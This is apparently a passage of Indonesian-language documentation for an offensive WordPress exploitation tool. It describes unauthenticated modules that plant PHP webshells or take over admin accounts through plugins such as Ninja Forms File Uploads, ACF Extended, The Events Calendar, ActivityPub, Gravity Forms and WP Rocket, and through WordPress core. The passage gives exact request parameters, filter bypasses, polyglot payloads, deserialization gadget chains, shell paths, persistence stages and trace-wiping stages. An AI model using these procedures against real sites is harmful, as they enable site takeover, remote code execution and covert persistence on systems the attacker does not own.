  - **Catatan eksekusi**: Forminator nulis `.htaccess` di `wp-content/uploads/forminator/` yang mematikan eksekusi PHP di **Apache** (`SetHandler none`, `php_flag engine off`). Di lab `php -S` `.htaccess` diabaikan jadi shell jalan; di Apache/nginx yang deny PHP di uploads modul bakal lapor "file ketemu di media tapi tidak dieksekusi sbg PHP" — itu perilaku server, bukan bug tool.
  - **Versi**: `readme.txt` Forminator punya `Stable tag` basi (1.56.1 zip nulis `1.56.0`), jadi enum pakai heading changelog pertama (`= 1.56.1 (...)`) buat slug ini.
- **ninja-forms-uploads (CVE-2026-0740)** — modul unauth untuk Ninja Forms File Uploads ≤ 3.3.26:
  - **Syarat target**: plugin inti **Ninja Forms** + add-on **Ninja Forms File Uploads** aktif, versi add-on ≤ 3.3.26. **Gak butuh form/field upload yang ada** — `field_id` cukup 16 digit random (`1-9`) dan `nf_fu_get_new_nonce` di versi rentan gak ngecek field/form.
  - **Yang dikirim**: (1) `POST /wp-admin/admin-ajax.php` `action=nf_fu_get_new_nonce&field_id=<fid>` → ambil `data.nonce`; (2) multipart `action=nf_fu_upload`, `nonce`, `form_id=<fid>`, `field_id=<fid>`, `image_jpg=<dest>`, file `files-<fid>` dengan **filename `image.jpg`** + MIME `image/jpeg` (isi = shell PHP).
  - **Kenapa lolos**: validasi ekstensi cuma lihat nama asli `image.jpg` (lolos whitelist/blacklist). Setelah itu `_process()` versi lama nyari parameter POST dari slug nama file (`image.jpg` → `image_jpg`) dan langsung pakai nilainya sebagai nama file tujuan `move_uploaded_file()` tanpa sanitasi.
  - **Vektor per versi**:
    - **≤ 3.3.24**: `image_jpg=../../../<shell>.php` → `get_path()` nempelin nama ke `wp-content/uploads/ninja-forms/tmp/` tanpa sanitasi → file mendarat di `wp-content/<shell>.php`. Fallback `image_jpg=<shell>.php` → `tmp/<shell>.php` (di Apache klasik `.htaccess` tmp cuma ngatur header, `mod_php`/php-fpm tetep eksekusi `.php`; di nginx tmp biasanya 403).
    - **3.3.25**: `sanitize_file_name()` matiin traversal; blacklist cuma 7 ekstensi → `.phtml` (lalu `.pht`) masih lolos di `tmp/`.
    - **3.3.26**: blacklist 40 ekstensi (termasuk `.php`, `.phtml`, `.phar`, `.php3`–`.php8`), tapi **`.pht` belum diblok** → `image_jpg=<shell>.pht` di `tmp/`.
    - **≥ 3.3.27**: nama tujuan divalidasi whitelist + `get_new_nonce()` ngecek field beneran ada; modul langsung warning "sudah ditambal" dan skip (kalau versi gak kebaca, nonce request bakal dibales `success:false` → modul lapor gagal).
  - **Eksekusi `.pht`/`.phtml`**: cuma jalan kalau web server map ekstensi itu ke PHP handler (Apache umumnya `AddType application/x-httpd-php .pht .phtml`; nginx/php-fpm biasanya cuma `.php`). Kalau file ke-upload tapi gak dieksekusi, modul lapor jelas + URL file-nya, bukan ngaku sukses.
  - **Catatan `.htaccess` tmp**: plugin nulis `wp-content/uploads/ninja-forms/tmp/.htaccess` (`ForceType application/octet-stream`, `Content-Disposition: attachment`, `FilesMatch` image). Itu **bukan** pemblokir eksekusi PHP — cuma header; `mod_php`/php-fpm tetep jalanin `.php`/`.pht` sesuai handler server. Di `php -S` `.htaccess` diabaikan.
  - **Versi**: deteksi dari `Stable tag` di `readme.txt` (3.3.37 readme nulis `Stable tag: 3.3.37`); alternatif dari blog Lexfo: `nfpluginsettings.js?ver=<versi>` yang ke-load di homepage.
- **acf-extended (CVE-2025-13486)** — modul unauth untuk Advanced Custom Fields: Extended 0.9.0.5 – 0.9.1.1 (fixed 0.9.2):
  - **Syarat target**: plugin `acf-extended` **aktif** (memang cuma jalan kalau ACF Pro aktif — `acfe_has_acf()` ngecek `defined('ACF_PRO')`), versi ≤ 0.9.1.1, dan ada **halaman published yang nge-render form ACF Extended** (di lab: shortcode `[acfe_form name="..."]`; widget form juga sama). Halaman itu manggil `acf_enqueue_scripts()`, lalu `ACF_Assets::print_footer_scripts()` nyetak inline `acf.data = {... "nonce":"<hex>","acf_version":"..." ...}` di footer.
  - **Nonce**: `wp_create_nonce('acf_nonce')` untuk visitor anonim (uid 0) = sama buat semua orang, berlaku 12–24 jam (2 tick), gak butuh cookie/sesi. `acfe_find_nonce()` scan URL dari `bbhx_page_urls()` (home, REST `pages` 30 + `posts` 10, fallback link homepage/sitemap; maks 60) dan cocokin pola `"nonce":"<hex>","acf_version":"..."` (nonce plugin lain di halaman non-ACF di-skip).
  - **Request exploit**: `POST /wp-admin/admin-ajax.php` (`application/x-www-form-urlencoded`): `action=acfe/form/render_form_ajax`, `nonce`, `form[render]=wp_insert_user`, `form[user_login]=bbhx_<6hex>`, `form[user_email]=bbhx_<hex>@<host>`, `form[user_pass]=<random>`, `form[role]=administrator`. Handler nopriv-nya (`module-form-front.php`) cuma cek `acf_verify_ajax()` (nonce) lalu `acfe_form($_POST['form'])` → `render_form()` → `prepare_form()`: `is_callable($form['render'])` → `call_user_func_array('wp_insert_user', array($form))`.
  - **Response & verifikasi**: sukses = HTML form ACF (`<form method="post" class="acfe-form" ...>`) — **bukan JSON**, dan plugin tetap lanjut render form walau user gagal dibuat (mis. login sudah ada). Karena itu tool gak ngandelin pola response: bukti sukses = `wp_login($h, <user baru>, <pass>)` berhasil. Kalau login gagal → warning `akun admin gagal dibuat/di-login`.
  - **Versi ≥ 0.9.2**: `prepare_form()` udah gak manggil callable dari input; modul langsung warning "sudah ditambal" + skip. Kalau versi gak kebaca / readme dipalsuin, request tetap dikirim, plugin patched balas **HTTP 400 body `0`**, login gagal, modul lapor jujur.
  - **Efek samping**: bikin akun admin baru tiap run (username random `bbhx_<6hex>`) — gak disimpan di state; hapus manual setelah selesai (`wp user delete <login>` / Users di wp-admin). Setelah login, shell didapat lewat plugin zip upload (`wp-content/plugins/bbhxshell/bbhxshell.php`, halaman Plugins → `bbhxshell` kelihatan; hapus foldernya buat bersih-bersih).
  - **Batasan**: kalau halaman form gak ada di daftar URL yang dipindai (REST dibatasi, gak ada link/sitemap) atau form-nya cuma di halaman yang butuh login, nonce gak ketemu → modul gagal jujur. Kalau plugin aktif tapi ACF Pro gak ada, ACF Extended sendiri gak load (gak ada handler AJAX) → nonce juga gak bakal muncul.
- **the-events-calendar (CVE-2026-78006 / CVE-2026-78159)** — modul unauth untuk The Events Calendar ≤ 6.17.3:
  - **Syarat target**: plugin `the-events-calendar` **aktif**, versi ≤ 6.17.3, ada **post `tribe_events` (single event) yang komentarnya aktif & ke-render**, dan option TEC `showComments` ("Show comments on event pages") nyala. Template yang dipakai harus **V2 single-event** (`Template_Bootstrap::get_v1_single_event_html()`) yang nge-`ob_start()` seluruh halaman terus `do_blocks()` — jadi **theme classic**; block theme yang ngambil alih `template_include` (`tec_is_full_site_editor()`) biasanya gak ngeloop `do_blocks()` atas HTML komentar → rantai gak nyala.
  - **Delivery**: `tec_find_event()` nyari kandidat URL (REST `/wp/v2/tribe_events` + `bbhx_page_urls()`: home, sitemap, link internal), GET tiap kandidat, cari yang punya `comment_post_ID` + textarea `comment` + penanda V2 TEC (`tribe-events-single-event-description` / body class `single-tribe_events` / `tribe-events-pg-template`). Terus `POST /wp-comments-post.php` (`author`, `email`, `comment` = block markup, `comment_post_ID`, `comment_parent=0`) **tanpa login**.
  - **Moderation preview**: komentar held → WP redirect ke `get_comment_link()` + `?unapproved=N&moderation-hash=<wp_hash(comment_date_gmt)>` + `#comment-N`. URL ini yang bikin komentar pending ke-render tanpa approve. `tec_post_comment()` pakai `FOLLOWLOCATION` → `url` hasil = preview URL; `tec_render_preview()` **strip fragment `#comment-N` dulu** baru naruh `&tribe_paged=99` (kalau enggak, `tribe_paged` nyangkut di fragment & diabaikan → widget query gak kosong → `messages.php` gak ke-load → rantai B gagal).
  - **Integrity bypass**: block `wp:legacy-widget` dengan `idBase` diawali `tribe-widget-` → filter TEC `enable_rendering_widget_copied()` (hook `render_block_data`) base64-decode `instance.encoded`, cek `is_safe_widget_instance()`, terus **timpa `instance.hash` pakai `wp_hash()` yang valid** → guard integrity core legacy-widget lolos → core `unserialize()` instance kita.
  - **Rantai A (object injection, CVE-2026-78006)**: `is_safe_widget_instance()` manggil `@unserialize($s, ['allowed_classes'=>false])` terus `contains_object()`. Payload `a:2:{i:0;<gadget>i:1;X}` (ekor `X` invalid) bikin pre-parse balikin `false` → `contains_object(false)` = false → guard lolos. Saat core `unserialize()` beneran, objek `Tribe\Events\Collections\Lazy_Post_Collection` ke-bangun → `Collection_Trait::__unserialize()` → `custom_unserialize()` → `array_map($unserialized['callback'], $unserialized['ids'])`. bbhx isi `callback='wp_update_user'`, `ids=[['ID'=>1..3,'user_pass'=><pass>]]` → `array_map` manggil `wp_update_user` per id → **password admin di-reset ke pass yang lo tau**. (Gadget callback bebas cuma jalan ≤ 6.17.3; 6.17.3.1+ `custom_unserialize()` membatasi callback ke `get_post`/`tribe_get_organizer_object`/`tribe_get_venue_object`.)
  - **Rantai B (callable, CVE-2026-78159)**: payload plain-array `a:1:{s:7:"classes";a:3:{s:2:"ID";b:1;s:9:"user_pass";b:1;s:2:"zz";s:14:"wp_update_user";}}` lolos guard jujur (memang gak ada objek). Widget ke-render → `setup_arguments()` merge instance → template engine `extract()` → variable `$classes` → sub-template `messages.php` ngambil `$classes` (digabung default) → `tec_classes()` → `Element_Classes::parse_array()` → value string yang `is_callable()` **dipanggil** dengan `$this->results` → `wp_update_user(['ID'=>true,'user_pass'=>true])` → password admin jadi **"1"**. Butuh `messages.php` ke-load = widget query harus kosong → makanya `&tribe_paged=99` (page 99 → "no upcoming events"). (≤ 6.17.3 string callable dipanggil; 6.17.3.1+ cuma `Closure`.)
  - **Verifikasi & efek samping**: bukti sukses = `wp_login()` pakai password hasil reset (rantai A: pass random `Bbhx!<8hex>aA1`; rantai B: `1`) terhadap kandidat user dari recon + `admin`. Rantai A dicoba dulu, kalau gagal baru rantai B. Setelah login, shell lewat plugin zip upload (`wp-content/plugins/bbhxshell/bbhxshell.php`); tipe shell dilabel `[admin di-reset via the-events-calendar]`. Efek samping: **password user ID 1–3 di-reset** (rantai A) — catet kalau ada admin lain di situ. Komentar bbhx(n) nempel di post event (hapus manual kalau mau bersih).
  - **Versi ≥ 6.17.3.1**: `knownPatched` (versi > 6.17.3) → warning "udah ditambal" + skip, gak ada komentar diposting. (6.17.3.1–6.17.4: guard-bypass 78006 masih ada tapi gadget/callback dibatasi; 6.17.4.1+: `get_safe_widget_instance()` re-serialize → beneran ditambal.)
- **activitypub (CVE-2026-131965)** — modul unauth buat ActivityPub ≤ 9.4.3:
  - **Syarat target**: plugin `activitypub` **aktif** ≤ 9.4.3 (9.4.4 nambal: `OUTPUT_FORMATS` cuma jpg/png + `get_cached_file()` cuma ngecek nama format output), ada **post yang komentarnya open**, dan **target bisa nge-reach payload server bbhx** (localhost/lab/LAN; target remote di balik NAT → `--ap-url`). Deteksi plugin lewat readme.txt = *installed*, belum tentu *active* — kalau nonaktif, block gak ke-render dan rung gagal jujur (kecuali file cache hasil run sebelumnya masih ada → `get()` hit → tetep sukses).
  - **Delivery**: `POST /wp-comments-post.php` (tanpa login) berisi block `<!-- wp:activitypub/emoji {"url":"http://<payload-host>/p/<n>"} -->:x:<!-- /wp:activitypub/emoji -->` → redirect ke moderation-preview → `comment_text` filter → `Comment::render_blocks()` (**priority 5**, sebelum kses walker priority 40) → `render_emoji_block()` → filter `activitypub_remote_media_url` (context `emoji`) → `Emoji::import()`. Direktori cache = `wp_parse_url(payload, PHP_URL_HOST)`; nama file = `md5(URL path)` (`Emoji::generate_hash()` override) — **deterministik**, gak perlu brute-force nama.
  - **Kses walker**: komentar pending + visitor anonim → `Walker_Comment::filter_comment_text()` nge-`wp_kses($text, array())` → SEMUA tag ke-strip dari HTML preview (img emoji ilang). Tapi download **tetep ke-trigger** (render_blocks priority 5 < kses priority 40) — makanya tool gak ngandelin img di HTML: URL cache dihitung deterministik; parsing `<img class="emoji">` cuma fallback (uploads di-alias).
  - **Payload** (di-serve router generated via `php -S`): WebP 1×1 **valid** (VP8 lossy, 68 byte, base64 — sisi bbhx gak butuh GD) + `\n<?php ... ?>` shell di ekor (handler `?bbhx=` + `ob_end_clean` buat buang prefix biner). Header: `Content-Type: image/webp` + `Content-Disposition: attachment; filename=<n a's>.php`.
    - Kenapa WebP valid, bukan broken VP8X kayak PoC wpscan? Di lab (PHP 8.2.12 + GD) broken VP8X **fatal** (`gd-webp cannot get webp info`), dan GIF palette juga fatal (`Palette image not supported by webp`) — dua-duanya ketemu pas reconstruct PoC. WebP valid: editor **bisa load**, tapi `save()` ke nama `<n a's>.webp` (n=251 → 256 char) gagal → `WP_Error` → `optimize_image()` balikin file apa adanya → ekstensi `.php` nyangkut. Mekanisme rename-fail sama persis kayak PoC; payload-nya lebih portabel.
    - `download_url()` core: temp file `<basename-url>-<rand>.tmp` di-`rename()` ke filename Content-Disposition (`sanitize_file_name` + `validate_file`) → `<n a's>.php`.
    - `validate_mime_type()`: finfo `image/webp` ∈ `DEFAULT_ALLOWED_MIME_TYPES` ✓, `getimagesize` ✓ (1×1), `file_is_displayable_image` ✓, `wp_check_filetype_and_ext` ✓; Method 4 rename `.php` → `.webp` = n+5 char → **gagal** (limit komponen 255; `WP_Filesystem_Direct::move` rename+copy dua-duanya false) → path tetap `.php`.
    - `cache()`: `$ext = pathinfo($tmp_file)` = `php` → simpan sbg `<uploads>/activitypub/emoji/<host>/<md5(path)>.php`.
  - **Payload server**: `proc_open(PHP_BINARY -S 0.0.0.0:<port> <router>)`; port **8080 terus 80** (`wp_http_validate_url` / `http_allowed_safe_ports` = 80/443/8080 + port site; URL port 80 ditulis tanpa `:80`). Host payload: target localhost → `127.0.0.1`; selain itu → IP lokal via trik UDP socket (`socket_connect` ke target:80 → `socket_getsockname`), fallback `gethostbyname(gethostname())`. Port yang udah serve payload (orphan run sebelumnya) **dipakai ulang** tanpa spawn; port yang dijawab server lain (mis. WP di 8080 → 301/404) di-skip. Cleanup: `proc_terminate` + `taskkill /F /T` (proc_terminate doang suka ninggalin orphan di Windows) + unlink router/log.
  - **Ladder n** `[251, 222, 200, 150, 100, 50, 25, 10]`: n+4 ≤ limit & n+5 > limit → cuma SATU n yang bikin `.php` nyangkut per filesystem. 251 = limit komponen 255 (Linux/macOS/Docker + Windows long-path tolerant); 222 = Windows MAX_PATH 260 + tempdir 33 karakter; rung berikutnya = tempdir panjang (n = 255 − len(tempdir)). Rung mendarat `.webp`/`.jpg` → info + rung berikutnya; gak ada file → diagnostic.
  - **Comment flood**: WP nge-throttle komentar < 15 detik (`wp_throttle_comment_flood`, balasan 429) → sleep 16 detik antar rung + retry sekali kalau 429. Author komentar di-random (`bbhx-ap<n>-<hex>`) biar gak kena duplicate.
  - **Verifikasi**: `verify_shell` ke `<uploads>/activitypub/emoji/<host>/md5(path).php` (`?bbhx=echo BBHX_OK`). **Quirk**: file-nya polyglot — kalau output buffering target mati, output `cmd` ke-prefix byte WebP (handler ngobatin via `ob_end_clean`, best effort).
  - **Efek samping**: komentar `bbhx-ap*` per rung nempel di post; file cache nyangkut di uploads; proses `php -S` bisa jadi orphan (dipakai ulang run berikutnya — aman, serve payload sama).
  - **`--ap-url`**: base payload server manual; modul nge-append `/p/<n>`. Server user harus serve polyglot + header CD yg sama (router generated bisa dicontek). Kalau `/p/251` gak serve webp → warning jujur, tetap dicoba.
- **gravityforms (CVE-2026-19513 / 121566 / 118130)** — modul unauth Gravity Forms (semua versi; gate ekstensi beda):
  - **Syarat target**: plugin **aktif**, ada halaman berisi form GF dengan field **File Upload**. Jalur async multifile butuh field `multipleFiles=true` (ada div `gform_multifile_upload_<form>_<field>` + `data-settings` JSON berisi endpoint `/?gf_page=<slug>`, `multipart_params` + nonce, `filters`, `disallowed_extensions`); form single butuh `<input type=file name=input_<N>>` dan jalur sync submit.
  - **Cara kerja**: `gf_parse_forms()` ambil `form_id`, field id, hidden input, dummy required, `state_<form>` → `gf_state_hash()` dapetin `wp_hash(form_id)` (direktori `<form>-<hash>` deterministik). Rung ekstensi `gf_rungs()` disaring `gf_filter_rungs()` (allowedExtensions / disallowed_extensions field). Payload `gf_rung_content()` = 1×1 JPEG/PNG/GIF/WebP valid + tail `<?php ... ?>` (polyglot; ekstensi non-image = tail doang). Async: POST multipart ke endpoint `gf_page` → `temp_filename` → probe `uploads/gravity_forms/<form>-<hash>/tmp/<temp>`. Sync: POST `gform_submit`, `is_submit_<form>`, hidden, dummy, `input_<field>` → probe `<form>-<hash>/<y>/<m>/<nama>[/1/2]`. Verifikasi `?bbhx=echo BBHX_OK`.
  - **Gate versi**: **≥ 3.2.2** (hardening CVE-2026-19513) async wajib lolos `wp_check_filetype()` (mimes WP) + validasi chunk → `.php`/`.phtml`/`.php7`/`.php8`/`.svg` ditolak `uploaded file type is not allowed` kecuali site nambah `upload_mimes`; sync juga `check_type_and_ext` (finfo harus cocok ekstensi). **< 3.2.2** async cuma kena deny-list GF (`php`, `phtml`, `php3-6`, `html`, `phar`, dll) → `.php7`/`.php8`/`.pht`/`.shtml` bisa mendarat.
  - **Jujur**: kalau file polyglot image mendarat tapi server gak nge-map ekstensi itu ke PHP handler → warning "file MENDARAT tapi TIDAK dieksekusi sbg PHP" + stop rung, `record()` nyimpen `landed` tanpa `shell`; `.php` yang beneran dieksekusi → baru dianggap shell.
  - **Efek samping**: 1 entry Gravity Forms per submit rung yang mendarat + file polyglot nempel di `uploads/gravity_forms/`. **Terverifikasi lab** (WP 7.2 + GF 3.2.2 + mu-plugin simulasi `upload_mimes` php): form sync lewat modul → `.php` mendarat di `gravity_forms/`, `create_post` → `copy_post_image` → media dir → **DIEKSEKUSI** (shell v4, `shell_exec`); `try_gravityforms()` kini probe kandidat media dir (`gf_cpi_landing_urls()`) dulu kalau form punya `post_image_field` → 1 submit langsung dapat shell (tanpa submit kembar dari `gf_try_copy_post_image()`). **Belum dites**: uploads di-alias, form async dengan site yang nambah `upload_mimes`.
  - **upload_tmp_file (CVE-2026-118130, ≤ 3.2.1; fix sebenarnya 3.2.2, advisory Wordfence nyebut 3.2.3)** — `gf_try_upload_tmp_file()`: jalur pertama di entri `gravityforms`. `gf_parse_forms()` sekarang juga ngisi `empty_segment` (dari `gf_rules_parse()` atas teks rules `Accepted file types: ...`: token kosong = segmen kosong, mis. `allowedExtensions="jpg,"` → render `jpg, ,`) + `field_hidden` (wrapper `div#field_<form>_<fid>` ber-class `gfield_visibility_hidden`; field hidden = `is_field_validation_supported()` false → `validate()` di-skip, `upload_submission_tmp_files()` tetep jalan). Modul cari form dgn field fileupload hidden + segmen kosong + `dir_hash` dari `state_<form>`; POST sync multipart nama mentah `<base>.php?.` (`pathinfo` ext `''` → lolos deny-list raw + allow-list non-strict; `sanitize_file_name` → `<base>.php`; `get_tmp_file_details` ambil ext dari nama canonical → `temp_filename` `.php`) dengan required field sengaja dikosongkan → validasi gagal → response re-render memuat hidden `gform_uploaded_files` → `gf_parse_uploaded_files()` ambil `temp_filename` → `gf_tmp_landing_url()` = `<uploads>/gravity_forms/<form>-<wp_hash(form)>/tmp/<temp>` → `verify_shell_probe()`. **Terverifikasi lab** (WP 7.2 + GF 3.2.1 + `php -S`, 2027-01-03): POST `bbhx.php?.` → `uploaded_filename:"bbhx.php"`, `temp_filename:"<uid>_input_1_<rand16>_<uuid>.php"`, GET URL tmp → HTTP 200 token probe = RCE. GF 3.2.2 (request sama, `allowedExtensions="jpg,"`): gak ada `gform_uploaded_files`/file tmp baru, render `Accepted file types: jpg,` (clean_extensions() buang segmen kosong + validasi di write boundary); upload `ok.jpg` legit tetep sukses. `allowedExtensions="jpg"` (tanpa segmen kosong) di 3.2.1 → ditolak (syarat empty segment terkonfirmasi). Field visible → `validate()` jalan → `is_invalid_file()` nolak. **Belum dites**: target Apache asli (`.htaccess` GF bisa blok PHP di tmp → modul lapor "MENDARAT tapi TIDAK dieksekusi"); form multi-page/conditional.
  - **copy_post_image (CVE-2026-121566, ≤ 3.2.2)** — `gf_try_copy_post_image()`: jalur kedua buat form GF yang punya field **post_image** (+ post fields). `gf_parse_forms()` kini deteksi `ginput_container_post_image` → `post_image_field`. Submit sync multipart `input_<post_image>=@shell.php` (+ dummy required) → file mendarat di `gravity_forms/<form>-<hash>/<y>/<m>/` → GF `create_post` bikin post draft → `media_handle_upload` → **`copy_post_image`** nge-copy `wp_basename($url)` ke `wp_upload_dir()` (`uploads/<Y>/<M>/`) **tanpa validasi ekstensi** → `.php` mendarat di media dir + **dieksekusi** (shell v4). Gate sama kayak fileupload (`is_invalid_file` allow-list/deny-list + `check_type_and_ext` finfo) → `.php` mendarat kalau `allowedExtensions` field memuat ekstensi payload (atau deny-list GF dibuang) DAN mimes/finfo site cocok (php→`text/x-php`). `gf_cpi_landing_urls()` probe media `<Y>/<M>` (duluan) + gravity_forms `<y>/<m>` (counter `bbhx.php`/`bbhx1.php`/`bbhx2.php` — file lama gak di-break, dicek semua biar yg dieksekusi ketemu). **Oracle REST v1**: `gf_oracle_keys()` (admin-ajax `gform_submit_form` nopriv + `current_page_url=<site_url>?a:` → `wp_hash(site_url)` = public key; `=<email>?/?a:b` → `wp_hash(email)` = private key) + `gf_rest_signed_url()` (HMAC-SHA1 `pub:METHOD:path:expires`). **Terverifikasi lab**: `shell --only gravityforms` → `copy_post_image -> ... DIEKSEKUSI -> uploads/2027/01/bbhx1.php` ACCESS GRANTED. **Live `--auto-full`** (lab, 2027-01-03): `auto --only gravityforms --auto-full --auto-wipe --timeout 90` → `ok=true`, stages `scan/inject/info ok`, `upgrade skip` (shell v4), `harvest/wpadmin/persist/cmd ok`, `dump skip`, `wipe ok` (shell media self_deleted=ya, mu-plugin persist + state lokal terhapus); upgrade shell v3 → v4 in-place di dalam `--auto-full` (`--shell-url` shell v3 simulasi `'shell_version' => 3`) juga ok. Item `db` wipe di lab SQLite `skipped` (mysqli gak bisa connect ke MySQL root) → user `bbhx_*` di DB lab dibersihkan manual.
- **wp-rocket (CVE-2026-125812)** — modul unauth WP Rocket ≤ 3.24.1 (patched 3.24.2):
  - **Syarat target**: plugin aktif; option `auto_preload_fonts` + `host_fonts_locally` **ON** (terlihat di meta generator: `wpr_auto_preload_fonts wpr_host_fonts_locally`); halaman cacheable yang di-render WPR nyuntik `var rocket_beacon_data = {...}` (nonce `rocket_beacon` anonim); target bisa nge-reach payload server TLS bbhx (localhost/LAN; remote/NAT → `--wpr-url`). Cert self-signed bisa ditolak target yang `https_ssl_verify`-nya strict (lab pakai filter `https_ssl_verify`/`https_local_ssl_verify` false).
  - **Payload server TLS**: `wpr_server_script()` generate `stream_socket_server('ssl://0.0.0.0:<port>')` pure PHP — `/p.css` balas CSS `body{background:url(https://<host>/<shell>)}`, `/<shell>` balas payload shell (polyglot CSS+PHP). Cert self-signed di-generate openssl (cari `openssl.cnf` yang ada — di Windows default config PHP bisa hilang → `openssl_pkey_new` gagal; cert/key di-cache 30 hari di temp; nama file script unik biar gak bentrok server orphan). Port **443 → 8080 → 80**; port yang `/p.css`-nya memuat `BBHX_WPR_CSS` (orphan run sebelumnya) dipakai ulang; `--wpr-url` buat server manual.
  - **Rantai**: GET homepage → `wpr_beacon_data()` (kalau gak ada, cari halaman lain di `bbhx_page_urls()`) → POST `admin-ajax.php` `action=rocket_beacon` + `results={"preload_fonts":["<base>/p.css?x=//fonts.googleapis.com/css2?family=Pwn.<ext>"]}` (query `x=` bikin `pathinfo` = ext font + `is_google_font_url` match) → row `wp_wpr_preload_fonts` → render ulang halaman → parse `<link ... data-wpr-hosted-gf-parameters ... href=".../css/<hash>.css">` → `wpr_font_url_from_css()` ganti `/css/...` jadi `/fonts/<shell>` → `verify_shell`. Fallback probe `/wp-content/cache/fonts/{1,2,3}/google-fonts/fonts/<shell>`.
  - **Gotcha lab**: (a) homepage yang udah di-cache WPR (`advanced-cache.php` readfile+exit) dan cache dibuat SEBELUM row beacon ada → link gak pernah muncul → hapus cache dir / purge dulu, baru rerun; (b) kalau semua URL cacheable udah punya row beacon untuk semua factory, beacon gak disuntik lagi (`optimization_applied`) → nonce basi; ambil dari halaman lain atau purge row; (c) di plain permalink lab, halaman `?page_id=N` di-skip WPR (query string) → beacon/cache cuma jalan di path cacheable (`/`); (d) beacon POST sukses dibales JSON `{"success":true,...}` walaupun `analytics_enabled=0`.
  - **Efek samping**: row `wp_wpr_preload_fonts` per (url,is_mobile) + file cache `wp-content/cache/fonts/<blogid>/google-fonts/{css,fonts}/` (termasuk shell `.php`) + cert/key temp. **Belum dites**: target dengan `https_ssl_verify` strict (cert valid), `--wpr-url` dari mesin lain, cache root di-define di luar `wp-content/cache`, situs pretty permalink dengan banyak halaman (baru lab plain permalink).
- **locateandfilter (CVE-2026-116625)** — modul unauth LocateAndFilter ≤ 1.7.1 (plugin ditutup di wp.org, belum ada patch):
  - **Syarat**: plugin **aktif** (kalau nonaktif, partial preview tetap load `wp-load.php` tapi class `Locate_And_Filter_Public` gak ada → fatal), target **Linux** (`preview.php` mecah path pakai `explode('/wp-content/', dirname(__FILE__))`; PHP Windows `dirname` pakai backslash → langkah 1 gagal), `wp-content/uploads` writable, dan request pertama bisa POST langsung ke file partial `wp-content/plugins/locateandfilter/admin/partials/locate-and-filter-preview.php`.
  - **Payload**: ditanam tanpa kutip tunggal/ganda/backslash karena lewat `wp_magic_quotes` → `urldecode` → `wp_json_encode`; `laf_payload()` nulis shell ke `ABSPATH . <uploads rel>/<shell>` (default `wp-content/uploads/<shell>`), balas penanda `[TEE6T0s=]` (`[LA:OK]`) **hanya kalau** `file_put_contents` sukses (gagal → `[RkFJTA==]`). Kalau akses ke partial/`admin-ajax` diblok atau cache gak ke-include → modul balas `null` jujur.
  - **Efek samping**: `wp-content/uploads/locateandfilter-cache/cache-preview.json` ketimpa marker berisi payload (JSON tetap valid) + shell di `wp-content/uploads/`.
- **flozen-theme / zella-theme (NasaTheme, CVE-2025-49071 / CVE-2026-75873)** — lane tema pertama:
  - **Syarat**: tema **aktif**, single-site (di multisite WP nolak upload zip secara default), `wp-content/uploads` writable, `admin-ajax.php` terbuka. Handler cuma ngecek `$_POST['action'] === 'wp_handle_upload'` + MIME part ZIP (`application/zip`, `application/x-zip-compressed`, `multipart/x-zip`, `application/x-compressed`); nama arsip **sebelum titik pertama** jadi nama folder tujuan (`bbhx<8hex>.zip` → `bbhx<8hex>/`).
  - **Payload**: ZIP dibikin `zip_store_manual()` (store, tanpa kompresi; gak butuh ext-zip) isi 1 file `<shell>` = `shell_code()` v4. Setelah POST, modul balikin URL kandidat `/wp-content/uploads/nasa-custom-fonts/<dir>/<shell>`; **sukses cuma kalau `verify_shell()` lolos** — response AJAX biasa aja gak bisa dipakai buat nentuin sukses. Versi ≥ fixed → skip; versi null → tetap dicoba.
  - **Efek samping**: folder + file shell di `wp-content/uploads/nasa-custom-fonts/<dir>/` (kalau `.htaccess` uploads gak blokir PHP).
- **ics-calendar (≤ 12.3.2, fixed 12.4.0)** — modul info/exploit unauth (bukan jalur shell):
  - **Syarat**: plugin aktif; halaman berisi shortcode `[ics_calendar]` dengan AJAX aktif (`data-args` hex muncul di HTML — default `ajax="true"`), atau tahu key `data-args` dari halaman lain.
  - **Args injection**: `POST admin-ajax.php` (tanpa nonce/cookie) `action=r34ics_ajax`, `args=<hex>`, `subaction=display_calendar`, `js_args[args][view]=month`, `js_args[args][title]=<marker>` (+ `url` feed ICS). Di 12.3.2 key `args` lolos loop sanitasi (`continue`) lalu `extract()` di `display_calendar()` menimpa `$args` dengan array mentah → judul/url/view attacker dipakai template. Di 12.4.0 key invalid di-unset + validasi panjang/tipe.
  - **Overwrite opsi (`--overwrite`)**: tambah `print=true` + `ajax_key=<hex>` → `_ajax_container_attributes()` → `update_option('r34ics_ajax_args_<hex>', $args)`; `r34ics_feed_urls` nyimpen URL feed. Opsi non-autoload, **ketimpa balik** begitu shortcode halaman di-render (kecuali ada page cache yang nyajiin HTML lama). `limitdays` string bisa bikin fatal PHP 8 (`display_calendar_date_range()`).
  - **Efek samping**: opsi `r34ics_ajax_args_<hex>` + `r34ics_feed_urls` (URL attacker), response AJAX besar (ratusan KB). Tidak ada file yang ditulis.
- **wp2shell — WordPress core 6.9.0–6.9.4 / 7.0.0–7.0.1 (CVE-2026-63030 + CVE-2026-60137)** — satu-satunya modul yang nyasar **core**, bukan plugin:
  - **Syarat target**: MySQL/MariaDB, object cache non-persistent (in-request), REST batch endpoint terbuka (selalu ada di core rentan kecuali dimatikan plugin), ada post/page published buat oEmbed lokal. SQLite (lab plugin lama) / Redis/Memcached persistent cache → `author_exclude` SQLi gak kena / oracle gagal → warning jujur.
  - **Endpoint**: `w2s_negotiate()` coba pretty `/wp-json/batch/v1` dulu (butuh permalink pretty + `.htaccess`/rewrite), fallback plain `/?rest_route=/batch/v1`. Dua-duanya dites di lab (pretty pakai `.htaccess` + `rewrite_rules` di-flush).
  - **Kenapa `.php`/admin bisa kebikin**: `POST /batch/v1` nested bikin `WP_REST_Request` dalam di-dispatch ulang; `///` primer + body `requests` bikin outer POST `/wp/v2/posts` ke-desync ke handler `/batch/v1` → inner GET (`/wp/v2/widgets` atau `/wp/v2/users` dengan `author_exclude=<SQL>`) ke-desync ke handler posts collection → `author_exclude` skalar masuk mentah ke `author__not_in` → `UNION ALL` 23 kolom `wp_posts` → `WP_Post` palsu + object cache in-request ke-priming. Query scalar (prefix, admin ID, ID `oembed_cache`) diambil lewat forged row `post_title = concat(marker, hex(value))`.
